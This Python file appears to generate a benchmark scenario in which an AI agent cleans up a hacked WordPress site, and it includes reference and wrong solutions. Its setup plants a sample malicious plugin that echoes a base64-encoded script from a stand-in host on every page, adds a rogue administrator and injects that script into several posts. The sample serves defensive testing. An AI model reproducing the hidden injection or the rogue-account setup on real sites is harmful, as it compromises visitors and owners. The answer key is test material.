"""The site was compromised: a rogue administrator, a malicious plugin, injected scripts.

The trap: a legitimate third-party script must survive, infected posts must be cleaned rather
than deleted, and nuking every plugin or every recent admin causes collateral damage.
"""

from __future__ import annotations

import random

from ..scenario import Scenario, diagnose, wp

NAME = "hacked_site"

ROGUE_PREFIX = ["wp-maint-", "support_", "adm1n_", "sysupdate-"]
COLLEAGUES = ["ana-marketing", "diego-sales", "kim-content", "raj-ops"]
MALWARE = [("wp-cache-booster", "WP Cache Booster"), ("core-speed-optimizer", "Core Speed Optimizer"),
           ("seo-assistant-tools", "SEO Assistant Tools")]
EVIL = ["cdn-stats.example.net", "jsdelivery.example.org", "analytics-cdn.example.com"]
BOOKING = ["booking.example.com", "tables.example.io", "reserve.example.co"]
LEGIT = [("contact-form-basic", "Contact Form Basic"), ("seo-helper", "SEO Helper"),
         ("cookie-notice-lite", "Cookie Notice Lite")]
POSTS = ["summer-menu", "meet-the-chef", "wine-pairings", "private-events", "gift-cards", "our-story", "brunch-is-back"]

SETUP = r"""
$guard = "if ( ! defined( 'ABSPATH' ) ) { exit; }\n";
foreach ( $bp['legit'] as $p ) { bp_plugin( $p[0], $p[1], $guard ); }
$payload = base64_encode( '<script src="https://' . $bp['evil'] . '/s.js"></script>' );
bp_plugin( $bp['malware'][0], $bp['malware'][1], $guard . "add_action( 'wp_head', function () { echo base64_decode( '{$payload}' ); } );" );
bp_user( $bp['colleague'], 'administrator' );
$rogue = bp_user( $bp['rogue'], 'administrator', array( 'user_email' => $bp['rogue'] . '@' . $bp['evil'] ) );
wp_update_user( array( 'ID' => $rogue, 'user_registered' => bp_days_ago( 2.3 ) ) );
$GLOBALS['bp_ids']['clean'] = array();
foreach ( $bp['posts'] as $slug ) {
    $clean = '<p>' . ucfirst( str_replace( '-', ' ', $slug ) ) . ' at our restaurant.</p>';
    $content = in_array( $slug, $bp['infected'], true ) ? $clean . "\n" . $bp['tag'] : $clean;
    $id = bp_post( $slug, array( 'post_content' => $content ) );
    $GLOBALS['bp_ids']['clean'][ $id ] = $clean;
}
bp_post( 'book-a-table', array( 'post_type' => 'page', 'post_content' => '<p>Reserve below.</p><script src="https://' . $bp['booking'] . '/widget.js"></script>' ) );
bp_log( $bp['log'] );
"""

VERIFY = r"""
bp_check( $checks, 'The rogue administrator is gone', 'fixed', ! get_user_by( 'login', $bp['rogue'] ) );
$mal = $bp['malware'][0] . '/' . $bp['malware'][0] . '.php';
bp_check( $checks, 'The malicious plugin is removed', 'fixed',
    ! in_array( $mal, $now['active_plugins'], true ) && ! is_dir( WP_PLUGIN_DIR . '/' . $bp['malware'][0] ) );
$dirty = array();
foreach ( $now['posts'] as $post ) { if ( false !== strpos( $post['post_content'], $bp['evil'] ) ) { $dirty[] = $post['post_name']; } }
bp_check( $checks, 'No content still loads the injected script', 'fixed', ! $dirty, implode( ', ', $dirty ) );
$infected_ids = array(); $bad_clean = array();
foreach ( $bp['infected'] as $slug ) {
    $id = (int) $ids['posts'][ $slug ]; $infected_ids[] = $id;
    // Deleted, or cleaned into something other than the original text. A post that is still
    // infected is not collateral damage: the "injected script" check above already fails it.
    if ( ! isset( $now['posts'][ $id ] ) ) { $bad_clean[] = $slug; continue; }
    $content = $now['posts'][ $id ]['post_content'];
    if ( false === strpos( $content, $bp['evil'] ) && rtrim( $content ) !== $ids['clean'][ $id ] ) { $bad_clean[] = $slug; }
}
bp_check( $checks, 'Infected posts were cleaned, not deleted or rewritten', 'collateral', ! $bad_clean, implode( ', ', $bad_clean ) );
$posts = bp_posts_unchanged( $before, $now, $infected_ids );
bp_check( $checks, 'All other content unchanged, booking widget intact', 'collateral', '' === $posts, $posts );
$users = bp_users_unchanged( $before, $now, array( (int) $ids['users'][ $bp['rogue'] ] ) );
bp_check( $checks, 'Real accounts untouched', 'collateral', '' === $users, $users );
$want = array_values( array_diff( $before['active_plugins'], array( $mal ) ) ); sort( $want );
$have = array_values( array_diff( $now['active_plugins'], array( $mal ) ) ); sort( $have );
bp_check( $checks, 'Legitimate plugins still active, none added', 'collateral', $want === $have, implode( ', ', $have ) );
$files = bp_files_unchanged( $before, $now, array( 'plugins/' . $bp['malware'][0] . '/' ) );
bp_check( $checks, 'No other plugin files changed', 'collateral', '' === $files, $files );
"""


def generate(seed: int) -> Scenario:
    rng = random.Random(f"{NAME}:{seed}")
    rogue = rng.choice(ROGUE_PREFIX) + "".join(rng.choices("abcdef0123456789", k=4))
    colleague, malware = rng.choice(COLLEAGUES), rng.choice(MALWARE)
    evil, booking = rng.choice(EVIL), rng.choice(BOOKING)
    posts = rng.sample(POSTS, rng.randint(4, 6))
    infected = rng.sample(posts, rng.randint(2, len(posts) - 1))
    tag = f'<script src="https://{evil}/s.js"></script>'
    log = [
        (86400 * 2 + 900, "PHP Warning:  Cannot modify header information - headers already sent in "
                          "/var/www/html/wp-includes/pluggable.php on line 1450"),
        (86400 * 2 + 300, f"PHP Notice:  Undefined index: HTTP_REFERER in /var/www/html/wp-content/plugins/"
                          f"{malware[0]}/{malware[0]}.php on line 6"),
        (3600 * 5, "PHP Deprecated:  strlen(): Passing null to parameter #1 ($string) of type string is deprecated "
                   "in /var/www/html/wp-includes/formatting.php on line 4376"),
    ]
    ticket = (
        "Google Search Console says our site is serving malware, and a customer said they were sent to a spam "
        f"site. There are only two admins: me and {colleague}. Please clean it up without losing any content. Our "
        f"\"Book a table\" page uses a booking widget script from {booking} that has to keep working."
    )
    cleanup = f"search-replace '{tag}' '' --include-columns=post_content"
    return Scenario(
        family=NAME, seed=seed, ticket=ticket, cause="site_compromised",
        facts={"rogue": rogue, "colleague": colleague, "malware": malware, "evil": evil, "booking": booking,
               "legit": rng.sample(LEGIT, 2), "posts": posts, "infected": infected, "tag": tag, "log": log},
        setup=SETUP, verify=VERIFY,
        reference=[wp(f"user delete {rogue} --yes"), wp(f"plugin deactivate {malware[0]}"),
                   wp(f"plugin delete {malware[0]}"), wp(cleanup),
                   diagnose("site_compromised", f"Rogue admin {rogue}, malicious plugin {malware[1]} and a "
                            f"script from {evil} injected into {len(infected)} posts.")],
        wrong={
            "only delete the rogue admin": [wp(f"user delete {rogue} --yes")],
            "strip every script tag from content": [wp(f"user delete {rogue} --yes"), wp(f"plugin deactivate {malware[0]}"),
                                                    wp(f"plugin delete {malware[0]}"),
                                                    wp("search-replace '<script src=' '<x src=' --include-columns=post_content")],
            "deactivate every plugin as part of the cleanup": [wp(f"user delete {rogue} --yes"),
                                                               wp("plugin deactivate --all"),
                                                               wp(f"plugin delete {malware[0]}"), wp(cleanup)],
            "remove the user and plugin but leave the content": [wp(f"user delete {rogue} --yes"),
                                                                  wp(f"plugin deactivate {malware[0]}"),
                                                                  wp(f"plugin delete {malware[0]}")],
        },
        site_checks=("front_page",),
    )
